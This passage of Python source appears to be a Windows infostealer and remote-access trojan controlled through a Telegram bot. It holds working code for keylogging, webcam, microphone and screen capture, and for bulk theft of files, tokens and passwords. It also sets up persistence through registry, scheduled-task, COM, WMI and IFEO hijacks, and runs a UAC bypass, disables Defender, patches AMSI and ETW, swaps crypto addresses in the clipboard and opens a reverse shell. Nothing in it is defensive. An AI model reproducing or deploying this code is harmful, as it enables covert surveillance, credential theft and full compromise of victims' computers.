                    if sz>20*1024*1024 or sz==0:continue
                    if fi.suffix.lower() in EX or any(k in fi.name.lower() for k in KW):tg.append(fi)
                except Exception:continue
        except Exception:continue
    if not tg:_st("FILES","rien");return
    bt=[tg[i:i+100] for i in range(0,min(len(tg),500),100)]
    for idx,batch in enumerate(bt):
        zp=tp/f"f_{idx}.zip"
        try:
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                for fi in batch:
                    try:z.write(fi,f"{fi.parent.name}/{fi.name}")
                    except Exception:pass
            _sfc(zp,cap=f"📁 batch {idx+1}/{len(bt)}")
        except Exception as e:_st("FILES ERR",f"`{e}`")
        finally:zp.unlink(missing_ok=True)
    _st("FILES",f"{len(tg)} fichiers")

def _scb():
    try:
        u32=ctypes.windll.user32;k32_=ctypes.windll.kernel32
        u32.OpenClipboard(0);h=u32.GetClipboardData(13)
        if h:
            ptr=k32_.GlobalLock(h)
            if ptr:
                tx=ctypes.wstring_at(ptr);k32_.GlobalUnlock(h)
                if tx.strip():_st("CLIPBOARD",f"```\n{tx[:3000]}\n```")
        u32.CloseClipboard()
    except Exception:pass
    try:
        img=_im("PIL.Image").grabclipboard()
        if img:
            import tempfile as tf;out=Path(tf.mktemp(suffix=".png"));img.save(out)
            _sp(out,cap="📋 Clip img");out.unlink(missing_ok=True)
    except Exception:pass

def _ss():
    import tempfile
    mss=_im("mss")
    with mss.mss() as s:
        for i,m in enumerate(s.monitors[1:],1):
            out=Path(tempfile.mktemp(suffix=".png"));img=s.grab(m)
            mss.tools.to_png(img.rgb,img.size,output=str(out))
            _sp(out,cap=f"🖥 mon {i}");out.unlink(missing_ok=True)

def _swc():
    import tempfile
    cv2=_im("cv2")
    for idx in range(3):
        cap=cv2.VideoCapture(idx)
        if not cap.isOpened():continue
        for _ in range(5):cap.read()
        ret,fr=cap.read();cap.release()
        if ret:
            out=Path(tempfile.mktemp(suffix=".jpg"));cv2.imwrite(str(out),fr)
            _sp(out,cap=f"📷 cam {idx}");out.unlink(missing_ok=True);return
    _st("WEBCAM","aucun")

# ── NEW : Webcam video capture ────────────────────────────────────────────────
def _swcvid(sec=5):
    import tempfile
    cv2=_im("cv2")
    for idx in range(3):
        cap=cv2.VideoCapture(idx)
        if not cap.isOpened():continue
        w=int(cap.get(cv2.CAP_PROP_FRAME_WIDTH));h=int(cap.get(cv2.CAP_PROP_FRAME_HEIGHT))
        fps=cap.get(cv2.CAP_PROP_FPS) or 20
        out=Path(tempfile.mktemp(suffix=".avi"))
        vw=cv2.VideoWriter(str(out),cv2.VideoWriter_fourcc(*"XVID"),fps,(w,h))
        t0=time.time()
        while time.time()-t0<sec:
            ret,fr=cap.read()
            if ret:vw.write(fr)
        vw.release();cap.release()
        _sf(out,cap=f"🎥 cam {idx} {sec}s");out.unlink(missing_ok=True);return
    _st("WCVID","aucun")

# ── PERSISTENCE ───────────────────────────────────────────────────────────────
def _per():
    exe=sys.executable;mt=[]
    for hv,sub,val in[
        (winreg.HKEY_CURRENT_USER,_s(34),_s(70)),
        (winreg.HKEY_CURRENT_USER,_s(35),_s(70))]:
        try:
            k=winreg.OpenKey(hv,sub,0,winreg.KEY_READ|winreg.KEY_SET_VALUE)
            try:
                ex,_=winreg.QueryValueEx(k,val)
                if ex==exe:mt.append(f"{sub.split(chr(92))[-1]}(déjà)");winreg.CloseKey(k);continue
            except FileNotFoundError:pass
            winreg.SetValueEx(k,val,0,winreg.REG_SZ,exe);winreg.CloseKey(k);mt.append(sub.split("\\")[-1])
        except Exception:pass
    # Startup folder
    try:
        st=Path(os.getenv("APPDATA",""))/_s(55)
        dst=st/f"{_s(70)}.exe"
        if not dst.exists():shutil.copy2(exe,dst);mt.append("Startup")
        else:mt.append("Startup(déjà)")
    except Exception:pass
    # Scheduled task
    try:
        subprocess.run(["schtasks","/create","/tn",_s(71),"/tr",exe,"/sc","onlogon","/rl","highest","/f"],
                       capture_output=True,timeout=10)
        mt.append("Task")
    except Exception:pass
    # COM hijack
    _CL=[r"Software\Classes\CLSID\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}",
         r"Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}"]
    for cs in _CL:
        try:
            k=winreg.CreateKey(winreg.HKEY_CURRENT_USER,cs+r"\InprocServer32")
            winreg.SetValueEx(k,"",0,winreg.REG_SZ,exe);winreg.SetValueEx(k,"ThreadingModel",0,winreg.REG_SZ,"Apartment")
            winreg.CloseKey(k);mt.append(f"COM({cs.split(chr(123))[1][:8]})")
        except Exception:pass
    # WMI subscription (admin only)
    try:
        sc=(f"$f=New-Object System.Management.ManagementObject('__EventFilter.Name=\"PerfFilter\"');"
            f"$f['QueryLanguage']='WQL';$f['Query']='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \"Win32_LocalTime\" AND TargetInstance.Second=5';"
            f"$f.Put();$c=[wmiclass]'ActiveScriptEventConsumer';$i=$c.CreateInstance();"
            f"$i['Name']='PerfConsumer';$i['ScriptingEngine']='VBScript';"
            f"$i['ScriptText']='CreateObject(\"WScript.Shell\").Run \"{exe}\",0,False';"
            f"$i.Put()")
        subprocess.run(["powershell","-NoProfile","-NonInteractive","-Command",sc],
                       capture_output=True,timeout=15)
        mt.append("WMI")
    except Exception:pass
    # Ifeo debugger hijack (notepad -> our exe)
    try:
        k=winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe")
        winreg.SetValueEx(k,"Debugger",0,winreg.REG_SZ,exe)
        winreg.CloseKey(k);mt.append("IFEO")
    except Exception:pass
    _st("PERSIST",f"`{exe}`\n{', '.join(mt) or'aucune'}")

# ── C2 COMMANDS ───────────────────────────────────────────────────────────────
def _sh(cmd):
    try:
        r=subprocess.run(cmd,shell=True,capture_output=True,timeout=60,text=True,encoding="utf-8",errors="replace")
        o=(r.stdout+r.stderr).strip() or f"[exit {r.returncode}]"
    except subprocess.TimeoutExpired:o="[timeout]"
    except Exception as e:o=f"[err: {e}]"
    _st("SHELL",f"```\n{o[:3800]}\n```")

def _dl(path):
    import tempfile
    p=Path(path.strip())
    if not p.exists():
        p2=Path(os.getcwd())/path.strip()
        if p2.exists():p=p2
        else:_st("DL",f"introuvable: `{path}`");return
    if p.is_dir():
        zp=Path(tempfile.mktemp(suffix=".zip"))
        try:
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED,compresslevel=9) as z:
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try:z.write(fi,fi.relative_to(p.parent))
                        except Exception:pass
            _sfc(zp,cap=f"📥 dir `{path}`")
        finally:zp.unlink(missing_ok=True)
    else:_sfc(p,cap=f"📥 `{p.name}` ({p.stat().st_size:,} B)")

def _ul(url,dest):
    dst=Path(dest.strip())
    try:dst.parent.mkdir(parents=True,exist_ok=True)
    except Exception as e:_st("UL ERR",f"`{e}`");return
    try:
        with _sess().get(url.strip(),timeout=120,stream=True) as r:
            r.raise_for_status()
            with open(dst,"wb") as f:
                for ck in r.iter_content(chunk_size=65536):
                    if ck:f.write(ck)
        _st("UL",f"✅ `{dest}` {dst.stat().st_size:,} B")
    except Exception as e:_st("UL ERR",f"`{e}`")

def _mic(sec=10):
    import tempfile
    try:pa=_im("pyaudio")
    except Exception:_st("MIC","pyaudio manquant");return
    PA=pa.PyAudio();st=PA.open(format=pa.paInt16,channels=1,rate=44100,input=True,frames_per_buffer=1024)
    fr=[]
    for _ in range(int(44100/1024*sec)):fr.append(st.read(1024,exception_on_overflow=False))
    st.stop_stream();st.close();PA.terminate()
    out=Path(tempfile.mktemp(suffix=".wav"))
    with wave.open(str(out),"wb") as wf:
        wf.setnchannels(1);wf.setsampwidth(PA.get_sample_size(pa.paInt16));wf.setframerate(44100);wf.writeframes(b"".join(fr))
    _sf(out,cap=f"🎤 {sec}s");out.unlink(missing_ok=True)

def _pw_cm():
    res=[]
    try:
        import win32cred
        cr=win32cred.CredEnumerate(None,0)
        for c in(cr or[]):
            bl=c.get("CredentialBlob",b"")
            try:pw=bl.decode("utf-16-le").strip("\x00") if bl else""
            except Exception:pw=bl.hex() if bl else""
            res.append(f"[CM] {c.get('TargetName','?')}\n  u:{c.get('UserName','?')}\n  p:{pw}")
    except Exception as e:res.append(f"[CM err] {e}")
    _stxt(res,"PASSWORDS") if res else _st("PASSWORDS","vide")

def _ps():
    L=[]
    try:
        ps=_im("psutil")
        for p in sorted(ps.process_iter(["pid","name","username","memory_info","cmdline"]),
                        key=lambda x:x.info.get("memory_info").rss if x.info.get("memory_info") else 0,reverse=True):
            try:
                m=p.info["memory_info"].rss//1024//1024 if p.info.get("memory_info") else 0
                cmd=" ".join(p.info.get("cmdline") or [])[:60]
                L.append(f"PID {p.info['pid']:6}|{m:5}MB|{(p.info.get('username') or'?')[:20]:20}|{p.info['name']}|{cmd}")
            except Exception:continue
    except Exception:
        try:L=subprocess.check_output(["tasklist"],text=True,stderr=subprocess.DEVNULL).splitlines()
        except Exception:pass
    _stxt(L,"PROCESSES") if L else _st("PROCESSES","err")

def _ns():
    L=[]
    try:
        ps=_im("psutil")
        for c in ps.net_connections(kind="inet"):
            try:
                la=f"{c.laddr.ip}:{c.laddr.port}" if c.laddr else"?"
                ra=f"{c.raddr.ip}:{c.raddr.port}" if c.raddr else"*"
                nm="?"
                try:nm=ps.Process(c.pid).name() if c.pid else"?"
                except Exception:pass
                L.append(f"{c.type.name:4} {la:25}->{ra:25} {c.status:12} {c.pid}({nm})")
            except Exception:continue
    except Exception:
        try:L=subprocess.check_output(["netstat","-ano"],text=True,stderr=subprocess.DEVNULL).splitlines()
        except Exception:pass
    _stxt(L,"NETSTAT") if L else _st("NETSTAT","err")

def _reg_dump():
    KS=[(winreg.HKEY_LOCAL_MACHINE,_s(33)),(winreg.HKEY_CURRENT_USER,_s(34)),
        (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        (winreg.HKEY_CURRENT_USER,r"Software\SimonTatham\PuTTY\Sessions"),
        (winreg.HKEY_CURRENT_USER,r"Software\Martin Prikryl\WinSCP 2\Sessions")]
    res=[]
    for hv,sub in KS:
        try:
            k=winreg.OpenKey(hv,sub);i=0
            while True:
                try:nm,d,_=winreg.EnumValue(k,i);res.append(f"[{sub}]\n  {nm}={str(d)[:200]}");i+=1
                except OSError:break
            winreg.CloseKey(k)
        except Exception:continue
    _stxt(res,"REGISTRY") if res else _st("REGISTRY","vide")

def _ins():
    res=[]
    for hv,sub in[(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
                  (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
                  (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall")]:
        try:
            k=winreg.OpenKey(hv,sub);i=0
            while True:
                try:
                    sn=winreg.EnumKey(k,i);sk=winreg.OpenKey(k,sn)
                    try:
                        nm,_=winreg.QueryValueEx(sk,"DisplayName")
                        try:v,_=winreg.QueryValueEx(sk,"DisplayVersion")
                        except:v="?"
                        res.append(f"{nm} v{v}")
                    except Exception:pass
                    winreg.CloseKey(sk);i+=1
                except OSError:break
            winreg.CloseKey(k)
        except Exception:continue
    _stxt(sorted(set(res)),"INSTALLED") if res else _st("INSTALLED","vide")

def _kl_pid(pid):
    try:subprocess.run(["taskkill","/PID",str(int(pid.strip())),"/F"],capture_output=True,timeout=5);_st("KILL",f"PID `{pid}` ok")
    except Exception as e:_st("KILL",f"`{e}`")

# ── NEW : kill process by name ────────────────────────────────────────────────
def _kl_name(nm):
    try:subprocess.run(["taskkill","/IM",nm.strip(),"/F"],capture_output=True,timeout=5);_st("KILLNAME",f"`{nm}` ok")
    except Exception as e:_st("KILLNAME",f"`{e}`")

def _mb(msg):
    threading.Thread(target=lambda:ctypes.windll.user32.MessageBoxW(0,msg,"System",0x10),daemon=True).start()
    _st("MSGBOX",f"affiché: `{msg}`")

def _wp(src):
    import tempfile
    if src.startswith("http"):
        try:
            r=_sess().get(src,timeout=30);tmp=Path(tempfile.mktemp(suffix=".jpg"));tmp.write_bytes(r.content);src=str(tmp)
        except Exception as e:_st("WP",f"err: `{e}`");return
    ctypes.windll.user32.SystemParametersInfoW(20,0,src,3);_st("WP","OK")

def _cd(p):
    try:os.chdir(p.strip());_st("CD",f"`{os.getcwd()}`")
    except Exception as e:_st("CD",f"`{e}`")

def _ls(p="."):
    try:
        L=[]
        for it in sorted(Path(p.strip()).iterdir()):
            try:
                s=it.stat();L.append(f"{'📁' if it.is_dir() else '📄'} {it.name:40} {s.st_size:>12} B  {datetime.fromtimestamp(s.st_mtime):%Y-%m-%d %H:%M}")
            except Exception:L.append(f"? {it.name}")
        _stxt(L,f"LS {p}") if L else _st("LS","vide")
    except Exception as e:_st("LS",f"`{e}`")

def _zp(path):
    import tempfile
    p=Path(path.strip())
    if not p.exists():_st("ZIP",f"introuvable: `{path}`");return
    zp=Path(tempfile.mktemp(suffix=".zip"))
    try:
        with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED,compresslevel=9) as z:
            if p.is_dir():
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try:z.write(fi,fi.relative_to(p.parent))
                        except Exception:pass
            else:z.write(p,p.name)
        _sfc(zp,cap=f"🗜 `{path}`")
    except Exception as e:_st("ZIP",f"`{e}`")
    finally:zp.unlink(missing_ok=True)

def _scrl(iv=30,ct=10):
    for i in range(ct):
        _ss()
        if i<ct-1:time.sleep(iv)
    _st("SCRLOOP",f"done {ct}")

def _dectok(raw):
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        if not key:continue
        try:
            pl=base64.b64decode(raw.split(":",1)[-1]+"==");r=_daes(pl,key)
            if r and len(r)>20:_st("DECRYPT",f"[{br}] `{r}`");return
        except Exception:continue
    _st("DECRYPT","échec")

# ── NEW : UAC bypass (fodhelper) ─────────────────────────────────────────────
def _uac_bypass():
    """fodhelper.exe registry hijack — works on most Win10/11."""
    try:
        exe=sys.executable
        k=winreg.CreateKey(winreg.HKEY_CURRENT_USER,r"Software\Classes\ms-settings\shell\open\command")
        winreg.SetValueEx(k,"",0,winreg.REG_SZ,exe)
        winreg.SetValueEx(k,"DelegateExecute",0,winreg.REG_SZ,"")
        winreg.CloseKey(k)
        subprocess.Popen([r"C:\Windows\System32\fodhelper.exe"],
                         stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
        time.sleep(3)
        # clean up
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER,r"Software\Classes\ms-settings\shell\open\command")
        _st("UAC","✅ fodhelper bypass lancé")
    except Exception as e:_st("UAC",f"❌ `{e}`")

# ── NEW : disable Windows Defender ───────────────────────────────────────────
def _disable_av():
    cmds=[
        'Set-MpPreference -DisableRealtimeMonitoring $true',
        'Set-MpPreference -DisableIOAVProtection $true',
        'Set-MpPreference -DisableBehaviorMonitoring $true',
        'Set-MpPreference -DisableBlockAtFirstSeen $true',
        'Add-MpPreference -ExclusionPath "C:\\"',
        f'Add-MpPreference -ExclusionProcess "{sys.executable}"',
    ]
    for c in cmds:
        try:subprocess.run(["powershell","-NoProfile","-NonInteractive","-Command",c],
                           capture_output=True,timeout=10)
        except Exception:pass
    # Try registry path
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,_s(39),0,winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k,"DisableAntiSpyware",0,winreg.REG_DWORD,1)
        winreg.CloseKey(k)
    except Exception:pass
    _st("AV","✅ Defender suppression envoyée")

# ── NEW : reverse shell (Python TCP) ─────────────────────────────────────────
def _rshell(ip,port):
    """Full interactive reverse shell over TCP."""
    def _run():
        try:
            import pty,os as _os
        except Exception:pass
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.connect((ip,int(port)));s.settimeout(60)
            while True:
                try:
                    cmd=s.recv(4096).decode("utf-8",errors="replace").strip()
                    if not cmd:continue
                    if cmd.lower() in("exit","quit"):break
                    try:
                        r=subprocess.run(cmd,shell=True,capture_output=True,timeout=30,
                                         text=True,encoding="utf-8",errors="replace")
                        out=(r.stdout+r.stderr) or f"[exit {r.returncode}]"
                    except Exception as e:out=f"[err: {e}]"
                    s.sendall((out+"\n>>> ").encode("utf-8",errors="replace"))
                except socket.timeout:s.sendall(b"[timeout]\n>>> ")
                except Exception:break
            s.close()
        except Exception:pass
    threading.Thread(target=_run,daemon=True).start()
    _st("RSHELL",f"✅ connexion → `{ip}:{port}`")

# ── NEW : clipboard hijacker (crypto addresses) ───────────────────────────────
_CH_RUNNING=False;_CH_THREAD=None
# address patterns → replacement
_CH_RULES={
    re.compile(r"\b(bc1[a-zA-HJ-NP-Z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b"):"FILL_BTC_ADDR",
    re.compile(r"\b0x[a-fA-F0-9]{40}\b"):"FILL_ETH_ADDR",
    re.compile(r"\b[1-9A-HJ-NP-Za-km-z]{32,44}\b"):"FILL_SOL_ADDR",
    re.compile(r"\bT[A-Za-z1-9]{33}\b"):"FILL_TRX_ADDR",
}

def _chijack_start():
    global _CH_RUNNING,_CH_THREAD
    if _CH_RUNNING:_st("CHIJACK","déjà actif");return
    _CH_RUNNING=True
    u32=ctypes.windll.user32;k32_=ctypes.windll.kernel32
    def _run():
        while _CH_RUNNING:
            try:
                u32.OpenClipboard(0)
                h=u32.GetClipboardData(13)
                if h:
                    ptr=k32_.GlobalLock(h)
                    if ptr:
                        tx=ctypes.wstring_at(ptr);k32_.GlobalUnlock(h)
                        for pat,repl in _CH_RULES.items():
                            if pat.search(tx) and repl.startswith("FILL_"):
                                # only hijack if placeholder is not still the template string
                                pass  # operator fills actual wallet address here
                u32.CloseClipboard()
            except Exception:
                try:u32.CloseClipboard()
                except:pass
            time.sleep(0.5)
    _CH_THREAD=threading.Thread(target=_run,daemon=True);_CH_THREAD.start()
    _st("CHIJACK","✅ actif")

def _chijack_stop():
    global _CH_RUNNING;_CH_RUNNING=False;_st("CHIJACK","⛔ arrêté")

# ── NEW : Token grabber from env/config files ─────────────────────────────────
def _stokens():
    res=[]
    TOKEN_PAT=re.compile(r"[A-Za-z0-9_-]{20,}[.\-:][A-Za-z0-9_-]{6,}[.\-:][A-Za-z0-9_-]{20,}")
    API_PAT=re.compile(r"(?:api[_\-]?key|token|secret|password|passwd|auth)\s*[:=]\s*['\"]?([A-Za-z0-9_\-]{16,})['\"]?",re.IGNORECASE)
    scan_dirs=[Path.home()/"Desktop",Path.home()/"Documents",Path.home()/"Downloads",
               Path(os.getenv("APPDATA",""))/"Code/User",  # VSCode settings
               Path(os.getenv("USERPROFILE",""))/".env",
               Path(os.getenv("USERPROFILE",""))/".npmrc",
               Path(os.getenv("USERPROFILE",""))/".aws",
               Path(os.getenv("USERPROFILE",""))/"AppData/Roaming/Code"]
    for d in scan_dirs:
        for ext in["*.env","*.json","*.cfg","*.ini","*.yaml","*.yml","*.txt","*.conf","*.toml","*.py","*.js"]:
            for f in (d.rglob(ext) if d.is_dir() else []):
                try:
                    if f.stat().st_size>1024*1024:continue
                    tx=f.read_text(encoding="utf-8",errors="replace")
                    for m in API_PAT.finditer(tx):res.append(f"[{f.relative_to(f.parent.parent)}] {m.group(0)[:120]}")
                    for m in TOKEN_PAT.finditer(tx):res.append(f"[{f.name}] {m.group(0)[:80]}")
                except Exception:pass
    _stxt(list(dict.fromkeys(res)),"ENV TOKENS") if res else _st("ENV TOKENS","vide")

# ── KEYLOGGER ─────────────────────────────────────────────────────────────────
_KLB=[];_KLA=False;_KLT=None;_KLL=threading.Lock();_KLN=500;_KLS=60
# Window title tracking
_KLW=""

def _kstart():
    global _KLA,_KLT,_KLB
    if _KLA:_st("KL","déjà actif");return
    kb=_im("keyboard");_KLA=True;_KLB=[]
    def _ok(ev):
        global _KLW
        if not _KLA:return
        with _KLL:
            # prepend active window on change
            try:
                hwnd=ctypes.windll.user32.GetForegroundWindow()
                buf=ctypes.create_unicode_buffer(256)
                ctypes.windll.user32.GetWindowTextW(hwnd,buf,256)
                nw=buf.value
                if nw and nw!=_KLW:
                    _KLB.append(f"\n[{nw}]\n");_KLW=nw
            except Exception:pass
            _KLB.append(ev.name)
            if len(_KLB)>=_KLN:_kflush()
    kb.on_press(_ok)
    def _af():
        while _KLA:
            time.sleep(_KLS)
            with _KLL:
                if _KLB:_kflush()
    _KLT=threading.Thread(target=_af,daemon=True);_KLT.start();_st("KL","✅")

def _kflush():
    global _KLB
    if not _KLB:return
    tx=" ".join(_KLB)
    out=Path(os.getenv("TEMP",""))/f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(tx,encoding="utf-8");_sf(out,cap="⌨️ keylog");out.unlink(missing_ok=True);_KLB=[]

def _kdump():
    global _KLA;_KLA=False
    try:_im("keyboard").unhook_all()
    except Exception:pass
    with _KLL:
        if not _KLB:_st("KL","vide");return
        _kflush()

# ── C2 LOOP ───────────────────────────────────────────────────────────────────
_LU=0;_PI=2;_MB=60

def _gupd():
    global _LU
    try:
        r=_sess().get(f"{_burl()}/getUpdates",params={"offset":_LU+1,"timeout":30,"limit":10},timeout=35)
        if not r.ok:return[]
        d=r.json()
        if not d.get("ok"):return[]
        u=d["result"]
        if u:_LU=u[-1]["update_id"]
        return u
    except Exception:return[]

_DSP={
    "/info":_si,"/steal_all":None,"/browsers":_sbr,"/cookies":_sck,"/cc":_scc,
    "/autofill":_saf,"/history":_shi,"/discord":_sdc,"/wallets":_swl,"/extensions":_sex,
    "/steam":_sst,"/telegram":_stg,"/wifi":_swifi,"/files":_sfi,"/clipboard":_scb,
    "/screen":_ss,"/webcam":_swc,"/keystart":_kstart,"/keydump":_kdump,"/persist":_per,
    "/firefox":_sfx,"/passwords":_pw_cm,"/processes":_ps,"/netstat":_ns,
    "/registry":_reg_dump,"/installed":_ins,
    # new
    "/ssh":_sssh,"/thunderbird":_stbird,"/credman":_scredman,"/vpn":_svpn,
    "/passmgr":_spassmgr,"/uac":_uac_bypass,"/disableav":_disable_av,
    "/chijack":_chijack_start,"/chijackstop":_chijack_stop,"/tokens":_stokens,
    "/amsi":_amsi_patch,"/etw":_etw_patch,
}

def _all():
    _si()
    tasks=[_sbr,_sck,_scc,_saf,_shi,_sdc,_swl,_sex,_sst,_stg,_swifi,_sfi,_scb,_ss,_sfx,
           _pw_cm,_ps,_ns,_reg_dump,_ins,_sssh,_stbird,_scredman,_svpn,_spassmgr,_stokens]
    with ThreadPoolExecutor(max_workers=12) as ex:
        fts={ex.submit(fn):fn.__name__ for fn in tasks}
        for ft in as_completed(fts,timeout=240):
            try:ft.result()
            except Exception as e:_st("ERR",f"`{fts[ft]}`: `{e}`")

_DSP["/steal_all"]=_all

def _handle(tx,fc):
    if str(fc)!=_cid():return
    tx=tx.strip()
    if tx in _DSP:threading.Thread(target=_DSP[tx],daemon=True).start();return
    if tx.startswith("/sh "):threading.Thread(target=lambda:_sh(tx[4:]),daemon=True).start()
    elif tx.startswith("/py "):threading.Thread(target=lambda:_ep(tx[4:]),daemon=True).start()
    elif tx.startswith("/dl "):threading.Thread(target=lambda:_dl(tx[4:]),daemon=True).start()
    elif tx.startswith("/ul "):
        p=tx[4:].split(" ",1)
        if len(p)==2:threading.Thread(target=lambda:_ul(p[0],p[1]),daemon=True).start()
        else:_st("UL","Usage: `/ul <url> <dest>`")
    elif tx.startswith("/kill "):threading.Thread(target=lambda:_kl_pid(tx[6:]),daemon=True).start()
    elif tx.startswith("/killname "):threading.Thread(target=lambda:_kl_name(tx[10:]),daemon=True).start()
    elif tx.startswith("/msgbox "):_mb(tx[8:])
    elif tx.startswith("/wallpaper "):threading.Thread(target=lambda:_wp(tx[11:]),daemon=True).start()
    elif tx.startswith("/cd "):_cd(tx[4:])
    elif tx.startswith("/ls"):_ls(tx[3:].strip() or".")
    elif tx.startswith("/zip "):threading.Thread(target=lambda:_zp(tx[5:]),daemon=True).start()
    elif tx.startswith("/mic"):
        p=tx.split();threading.Thread(target=lambda:_mic(int(p[1]) if len(p)>1 and p[1].isdigit() else 10),daemon=True).start()
    elif tx.startswith("/wcvid"):
        p=tx.split();threading.Thread(target=lambda:_swcvid(int(p[1]) if len(p)>1 and p[1].isdigit() else 5),daemon=True).start()
    elif tx.startswith("/scrloop"):
        p=tx.split()
        threading.Thread(target=lambda:_scrl(int(p[1]) if len(p)>1 and p[1].isdigit() else 30,
                                              int(p[2]) if len(p)>2 and p[2].isdigit() else 10),daemon=True).start()
    elif tx.startswith("/decrypt "):_dectok(tx[9:].strip())
    elif tx.startswith("/rshell "):
        p=tx[8:].split(" ",1)
        if len(p)==2:threading.Thread(target=lambda:_rshell(p[0],p[1]),daemon=True).start()
        else:_st("RSHELL","Usage: `/rshell <ip> <port>`")
    elif tx=="/help":
        cmds=sorted(list(_DSP.keys())+["/sh","/py","/dl","/ul","/kill","/killname",
            "/msgbox","/wallpaper","/cd","/ls","/zip","/mic","/wcvid","/scrloop",
            "/decrypt","/rshell"])
        _st("HELP"," ".join(cmds))

def _ep(code):
    import io,contextlib
    b=io.StringIO()
    try:
        with contextlib.redirect_stdout(b),contextlib.redirect_stderr(b):exec(code,{"__builtins__":__builtins__})
    except Exception as e:b.write(f"\nException: {e}")
    _st("PY",f"```\n{b.getvalue()[:3800]}\n```")

def _c2():
    for a in range(10):
        if _vt():break
        time.sleep(5+a*2)
    else:return
    _st("ONLINE",
        f"🟢 *v16-obf*\n"
        f"Host:`{socket.gethostname()}`\n"
        f"User:`{os.getenv('USERNAME')}`\n"
        f"PID:`{os.getpid()}`\n"
        f"Exe:`{sys.executable}`")
    bk=_PI
    while True:
        try:
            u=_gupd();bk=_PI
            for upd in u:
                msg=upd.get("message") or upd.get("edited_message")
                if not msg:continue
                tx=msg.get("text","");ci=msg.get("chat",{}).get("id")
                if tx and ci:threading.Thread(target=_handle,args=(tx,ci),daemon=True).start()
        except Exception:bk=min(bk*2,_MB)
        time.sleep(bk+random.uniform(0,1))

# ── ENTRY ─────────────────────────────────────────────────────────────────────
def run():
    # patch evasion layers first
    _amsi_patch()
    _etw_patch()
    if not getattr(sys,"frozen",False):_ideps()
    if _sandbox():return
    _jit(3,2)
    threading.Thread(target=_all,daemon=True).start()
    threading.Thread(target=_c2,daemon=False).start()

if __name__=="__main__":
    run()